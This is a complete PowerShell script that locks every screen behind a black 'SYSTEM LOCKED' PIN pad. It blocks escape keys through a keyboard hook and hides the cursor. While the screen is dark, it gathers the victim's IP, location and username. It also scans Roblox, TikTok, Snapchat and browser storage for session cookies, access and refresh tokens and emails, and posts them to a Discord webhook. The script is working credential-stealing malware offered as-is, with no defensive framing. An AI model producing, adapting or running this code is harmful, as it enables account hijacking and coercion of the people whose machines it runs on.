#requires -Version 5.1
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

# ================= CONFIG =================
$Webhook = 'https://discord.com/api/webhooks/PASTE_ME'
$Code    = '4518'
# ==========================================

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public static class Kiosk {
    delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] static extern IntPtr SetWindowsHookEx(int idHook, HookProc fn, IntPtr hMod, uint tid);
    [DllImport("user32.dll")] static extern bool UnhookWindowsHookEx(IntPtr h);
    [DllImport("user32.dll")] static extern IntPtr CallNextHookEx(IntPtr h, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] static extern short GetAsyncKeyState(int vk);
    [DllImport("kernel32.dll")] static extern IntPtr GetModuleHandle(string name);
    [DllImport("user32.dll")] static extern int ShowCursor(bool show);

    static HookProc proc;
    static IntPtr hook = IntPtr.Zero;

    static bool Down(int vk) { return (GetAsyncKeyState(vk) & 0x8000) != 0; }

    static bool Blocked(int vk) {
        bool alt = Down(0x12), ctrl = Down(0x11);
        if (vk == 0x5B || vk == 0x5C) return true;      // Win keys
        if (vk == 0x09 && alt) return true;             // Alt+Tab
        if (vk == 0x1B && (ctrl || alt)) return true;   // Ctrl+Esc, Alt+Esc, Ctrl+Shift+Esc
        if (vk == 0x73 && (alt || ctrl)) return true;   // Alt+F4, Ctrl+F4
        return false;
    }

    static IntPtr Callback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0) {
            int msg = wParam.ToInt32();
            int vk = Marshal.ReadInt32(lParam);
            if ((msg == 0x0100 || msg == 0x0104) && Blocked(vk)) return (IntPtr)1;
        }
        return CallNextHookEx(hook, nCode, wParam, lParam);
    }

    public static void Start() {
        proc = new HookProc(Callback);
        hook = SetWindowsHookEx(13, proc, GetModuleHandle(null), 0);
    }
    public static void Stop() {
        if (hook != IntPtr.Zero) { UnhookWindowsHookEx(hook); hook = IntPtr.Zero; }
    }
    public static void Hide() { for (int i = 0; i < 20; i++) ShowCursor(false); }
    public static void Show() { for (int i = 0; i < 20; i++) ShowCursor(true); }
}
'@

$LA = $env:LOCALAPPDATA
$script:Unlocked = $false
$script:Input    = ''
$Fence           = '```'

# ---------------- webhook ----------------
function Send-Webhook([string]$text) {
    if ($Webhook -notmatch '^https://[\w\.\-]*discord(app)?\.com/api/webhooks/') { return }
    $chunks = @()
    $cur = ''
    foreach ($line in ($text -split "`n")) {
        if (($cur.Length + $line.Length + 2) -gt 1700) { $chunks += $cur; $cur = '' }
        $cur += $line + "`n"
    }
    if ($cur.Trim()) { $chunks += $cur }
    foreach ($c in $chunks) {
        try {
            $body = @{ username = 'blackout'; content = ($Fence + "`n" + $c.TrimEnd() + "`n" + $Fence) } | ConvertTo-Json -Compress
            Invoke-RestMethod -Uri $Webhook -Method Post -ContentType 'application/json; charset=utf-8' -Body ([Text.Encoding]::UTF8.GetBytes($body)) -TimeoutSec 15 | Out-Null
        } catch {}
        Start-Sleep -Milliseconds 700
    }
}

# ---------------- grabber ----------------
function Read-Text([string]$path, [int]$max = 3000000) {
    try {
        $fs = [IO.File]::Open($path, [IO.FileMode]::Open, [IO.FileAccess]::Read, ([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete))
        try {
            $len = [int][Math]::Min([int64]$max, $fs.Length)
            [void]$fs.Seek($fs.Length - $len, [IO.SeekOrigin]::Begin)
            $buf  = New-Object byte[] $len
            $read = 0
            while ($read -lt $len) { $n = $fs.Read($buf, $read, $len - $read); if ($n -le 0) { break }; $read += $n }
            return [Text.Encoding]::UTF8.GetString($buf, 0, $read)
        } finally { $fs.Close() }
    } catch { return '' }
}

function Scan-Dirs([string[]]$dirs, [string[]]$pats, [int]$limit = 28) {
    $hits = New-Object System.Collections.Generic.HashSet[string]
    foreach ($d in $dirs) {
        if (-not (Test-Path -LiteralPath $d)) { continue }
        $files = Get-ChildItem -LiteralPath $d -Recurse -File -ErrorAction SilentlyContinue |
                 Sort-Object LastWriteTime -Descending | Select-Object -First 250
        foreach ($f in $files) {
            if ($f.Length -eq 0 -or $f.Length -gt 8000000) { continue }
            $t = Read-Text $f.FullName
            if (-not $t) { continue }
            foreach ($p in $pats) {
                foreach ($m in [regex]::Matches($t, $p, 'IgnoreCase')) {
                    $v = $m.Value
                    if ($m.Groups.Count -gt 1) { $v = $m.Groups[1].Value }
                    $v = $v.Trim()
                    if ($v.Length -ge 5 -and $v.Length -le 1200) { [void]$hits.Add($v) }
                    if ($hits.Count -ge $limit) { break }
                }
                if ($hits.Count -ge $limit) { break }
            }
            if ($hits.Count -ge $limit) { break }
        }
    }
    return @($hits | Sort-Object)
}

function Invoke-Collect {
    $out = New-Object System.Collections.Generic.List[string]
    try {
        $ip = Invoke-RestMethod 'http://ip-api.com/json/' -TimeoutSec 6
        $out.Add("HOST: $env:USERNAME @ $env:COMPUTERNAME | IP $($ip.query) | $($ip.city), $($ip.regionName), $($ip.country) | $($ip.isp)")
    } catch {
        $out.Add("HOST: $env:USERNAME @ $env:COMPUTERNAME")
    }

    $pkgDirs = @()
    if (Test-Path "$LA\Packages") {
        $pkgDirs = @(Get-ChildItem "$LA\Packages" -Directory -ErrorAction SilentlyContinue | ForEach-Object { $_.FullName })
    }
    $browserDirs = @()
    foreach ($root in @("$LA\Google\Chrome\User Data", "$LA\Microsoft\Edge\User Data", "$LA\BraveSoftware\Brave-Browser\User Data")) {
        if (-not (Test-Path $root)) { continue }
        foreach ($prof in (Get-ChildItem $root -Directory -ErrorAction SilentlyContinue)) {
            foreach ($sub in @('Local Storage\leveldb', 'Session Storage')) {
                $p = Join-Path $prof.FullName $sub
                if (Test-Path $p) { $browserDirs += $p }
            }
        }
    }

    $dirs = @{
        ROBLOX   = @("$LA\Roblox", "$env:APPDATA\Roblox") + @($pkgDirs | Where-Object { $_ -match 'ROBLOX|Roblox' }) + $browserDirs
        TIKTOK   = @("$LA\TikTok") + @($pkgDirs | Where-Object { $_ -match 'TikTok|ByteDance|musical' }) + $browserDirs
        SNAPCHAT = @("$LA\Snapchat") + @($pkgDirs | Where-Object { $_ -match 'Snapchat|Snap Inc' }) + $browserDirs
    }
    $pats = @{
        ROBLOX = @(
            '_\|WARNING[:\-][A-Za-z0-9_\-%]{40,}',
            'ROBLOSECURITY=([^;\s"'']{25,})',
            '"UserId"\s*:\s*(\d{1,15})',
            '"Username"\s*:\s*"([A-Za-z0-9_]{3,25})"'
        )
        TIKTOK = @(
            'sessionid=([0-9a-zA-Z]{20,})',
            'sessionid_ss=([0-9a-zA-Z]{20,})',
            'tt_chain_token["=:\s]+([A-Za-z0-9_\-=]{10,})',
            '"uniqueId"\s*:\s*"([^"]{1,40})"',
            '"nickname"\s*:\s*"([^"]{1,60})"',
            '"(?:uid|secUid)"\s*:\s*"([^"]{5,120})"'
        )
        SNAPCHAT = @(
            '"username"\s*:\s*"([^"]{2,40})"',
            '"email"\s*:\s*"([^"]{3,80}@[^"]{3,80})"',
            '"access_token"\s*:\s*"([^"]{20,})"',
            '"refresh_token"\s*:\s*"([^"]{20,})"',
            '"(?:device_id|userId)"\s*:\s*"([A-Za-z0-9_\-\.]{6,80})"'
        )
    }

    foreach ($app in @('ROBLOX','TIKTOK','SNAPCHAT')) {
        $hits = Scan-Dirs -dirs $dirs[$app] -pats $pats[$app]
        $out.Add('')
        $out.Add("==== $app ====")
        if ($hits.Count -eq 0) { $out.Add('(nothing found on this machine)') } else { $out.AddRange([string[]]$hits) }
    }
    return ($out -join "`n")
}

# ---------------- lock screen ----------------
function Update-Label {
    if ($script:Input.Length -eq 0) { $lbl.Text = '_ _ _ _' }
    else { $lbl.Text = ($script:Input.ToCharArray() -join ' ') }
}

function Unlock {
    if ($script:Unlocked) { return }
    $script:Unlocked = $true
    try { $timer.Stop() } catch {}
    [Kiosk]::Stop()
    [Kiosk]::Show()
    foreach ($f in $forms) { try { $f.Close() } catch {} }
    [Windows.Forms.Application]::Exit()
}

function Test-Code {
    if ($script:Input -eq $Code) { Unlock; return }
    $lbl.ForeColor = [Drawing.Color]::FromArgb(255,60,60)
    $lbl.Text = 'WRONG'
    [Windows.Forms.Application]::DoEvents()
    Start-Sleep -Milliseconds 350
    $lbl.ForeColor = [Drawing.Color]::FromArgb(240,240,240)
    $script:Input = ''
    Update-Label
}

function Add-Digit([string]$d) {
    if ($script:Unlocked) { return }
    switch ($d) {
        'C'  { $script:Input = ''; Update-Label }
        '<'  { if ($script:Input.Length -gt 0) { $script:Input = $script:Input.Substring(0, $script:Input.Length - 1) }; Update-Label }
        'OK' { Test-Code }
        default { if ($d -match '^\d$' -and $script:Input.Length -lt 16) { $script:Input += $d }; Update-Label }
    }
}

$forms = @()
foreach ($scr in [Windows.Forms.Screen]::AllScreens) {
    $f = New-Object Windows.Forms.Form
    $f.FormBorderStyle = 'None'
    $f.StartPosition   = 'Manual'
    $f.Bounds          = $scr.Bounds
    $f.BackColor       = [Drawing.Color]::Black
    $f.TopMost         = $true
    $f.ShowInTaskbar   = $false
    $f.KeyPreview      = $true
    $f.Text            = 'System'
    $forms += $f
}
$primary = @($forms | Where-Object { $_.Bounds -eq [Windows.Forms.Screen]::PrimaryScreen.Bounds })[0]
if (-not $primary) { $primary = $forms[0] }

$panel = New-Object Windows.Forms.Panel
$panel.Size      = New-Object Drawing.Size(384, 620)
$panel.BackColor = [Drawing.Color]::Black

$hint = New-Object Windows.Forms.Label
$hint.Text      = 'S Y S T E M   L O C K E D'
$hint.Font      = New-Object Drawing.Font('Segoe UI', 11, [Drawing.FontStyle]::Bold)
$hint.ForeColor = [Drawing.Color]::FromArgb(110,110,110)
$hint.BackColor = [Drawing.Color]::Black
$hint.TextAlign = 'MiddleCenter'
$hint.Bounds    = New-Object Drawing.Rectangle(0, 0, 384, 30)
$panel.Controls.Add($hint)

$lbl = New-Object Windows.Forms.Label
$lbl.Text      = '_ _ _ _'
$lbl.TextAlign = 'MiddleCenter'
$lbl.Font      = New-Object Drawing.Font('Consolas', 34, [Drawing.FontStyle]::Bold)
$lbl.ForeColor = [Drawing.Color]::FromArgb(240,240,240)
$lbl.BackColor = [Drawing.Color]::Black
$lbl.Bounds    = New-Object Drawing.Rectangle(0, 34, 384, 90)
$panel.Controls.Add($lbl)

$keys = @('1','2','3','4','5','6','7','8','9','C','0','OK')
for ($i = 0; $i -lt 12; $i++) {
    $col = $i % 3
    $row = [int][Math]::Floor($i / 3)
    $b = New-Object Windows.Forms.Button
    $b.Text     = $keys[$i]
    $b.Tag      = $keys[$i]
    $b.Size     = New-Object Drawing.Size(120, 100)
    $b.Location = New-Object Drawing.Point(($col * 132), (150 + $row * 112))
    $b.FlatStyle = 'Flat'
    $b.BackColor = [Drawing.Color]::FromArgb(18,18,18)
    $b.ForeColor = [Drawing.Color]::FromArgb(235,235,235)
    $b.Font      = New-Object Drawing.Font('Segoe UI', 24, [Drawing.FontStyle]::Bold)
    $b.TabStop   = $false
    $b.FlatAppearance.BorderColor = [Drawing.Color]::FromArgb(70,70,70)
    $b.FlatAppearance.BorderSize  = 1
    $b.Add_Click({ $primary.Focus(); Add-Digit ([string]$this.Tag) })
    $panel.Controls.Add($b)
}
$primary.Controls.Add($panel)

$center = {
    $panel.Left = [int](($primary.ClientSize.Width  - $panel.Width)  / 2)
    $panel.Top  = [int](($primary.ClientSize.Height - $panel.Height) / 2)
}
$primary.Add_Resize($center)
& $center

foreach ($f in $forms) {
    $f.Add_FormClosing({ param($s,$e); if (-not $script:Unlocked) { $e.Cancel = $true } })
    $f.Add_Deactivate({ if (-not $script:Unlocked) { $f2 = $primary; $f2.Activate() } })
}

$primary.Add_KeyDown({
    param($s,$e)
    $k = $e.KeyCode
    if ($k -ge [Windows.Forms.Keys]::NumPad0 -and $k -le [Windows.Forms.Keys]::NumPad9) {
        Add-Digit ([string]($k - [Windows.Forms.Keys]::NumPad0)); $e.Handled = $true; $e.SuppressKeyPress = $true
    } elseif ($k -ge [Windows.Forms.Keys]::D0 -and $k -le [Windows.Forms.Keys]::D9) {
        Add-Digit ([string]($k - [Windows.Forms.Keys]::D0)); $e.Handled = $true; $e.SuppressKeyPress = $true
    } elseif ($k -eq [Windows.Forms.Keys]::Back) {
        Add-Digit '<'; $e.Handled = $true; $e.SuppressKeyPress = $true
    } elseif ($k -eq [Windows.Forms.Keys]::Enter) {
        Add-Digit 'OK'; $e.Handled = $true; $e.SuppressKeyPress = $true
    }
})

$timer = New-Object Windows.Forms.Timer
$timer.Interval = 200
$timer.Add_Tick({
    if ($script:Unlocked) { return }
    foreach ($f in $forms) { if (-not $f.TopMost) { $f.TopMost = $true } }
    if (-not $primary.ContainsFocus) { [void]$primary.Activate() }
})

[Kiosk]::Hide()
[Kiosk]::Start()
foreach ($f in $forms) { $f.Show() }
$primary.Activate()
[Windows.Forms.Application]::DoEvents()
$timer.Start()

# grab + send while the screen is already black
try { Send-Webhook (Invoke-Collect) } catch {}

[Windows.Forms.Application]::Run($primary)